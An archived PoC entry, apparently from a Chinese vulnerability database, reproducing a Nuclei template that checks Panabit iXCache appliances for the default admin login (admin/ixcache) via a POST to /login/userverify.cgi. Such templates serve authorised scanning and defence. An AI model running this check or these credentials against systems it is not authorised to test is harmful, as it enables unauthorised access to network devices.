---
title: 'panabit-ixcache-default-login: Panabit iXCache - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit iXCache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/panabit-ixcache-default-login.yaml
biupoc_url: https://poc.biu.life/ti/a60Me7XLo7H_b0AtT7axsvHotv3kPTwYvFpqYmewAw0tkIfF4b3qdpzaqL3ObIvNRpRb2UrVNUOrOu2He_ylfYN4KzUdU_nvIUYirXQjpQ
references:
- https://s4e.io/tools/panabit-ixcache-default-login-scanner
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/panabit-ixcache-default-login.yaml
- https://prod0b43e6f-pic10.ysjianzhan.cn/upload/1v2x.pdf
---

# panabit-ixcache-default-login: Panabit iXCache - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a60Me7XLo7H_b0AtT7axsvHotv3kPTwYvFpqYmewAw0tkIfF4b3qdpzaqL3ObIvNRpRb2UrVNUOrOu2He_ylfYN4KzUdU_nvIUYirXQjpQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit iXCache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Panabit iXCache default admin login credentials were successful.

## PoC

```yaml
id: panabit-ixcache-default-login

info:
  name: Panabit iXCache - Default Admin Login
  author: ritikchaddha
  severity: high
  description: Panabit iXCache default admin login credentials were successful.
  reference:
    - http://forum.panabit.com/thread-10830-1-1.html
  metadata:
    max-request: 1
  tags: default-login,ixcache,panabit,vuln

http:
  - raw:
      - |
        POST /login/userverify.cgi HTTP/1.1
        Host: {{Hostname}}

        username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - ixcache

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "URL=/cgi-bin/monitor.cgi"

      - type: status
        status:
          - 200
# digest: 490a00463044022056fca33935723bb7cf81be185a245c87b1a00884ffe5da328d78ad843a9f21ff022030dc672d0edcb543406f5cfd5ce9d985d6684d8a0df8939cd846916638bf945b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_panabit-ixcache-default-login-panabit-ixcache-default-admin-login.yaml`](../../pocs/2025/2025_panabit-ixcache-default-login-panabit-ixcache-default-admin-login.yaml)


## 参考链接

- https://s4e.io/tools/panabit-ixcache-default-login-scanner
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/panabit-ixcache-default-login.yaml
- https://prod0b43e6f-pic10.ysjianzhan.cn/upload/1v2x.pdf
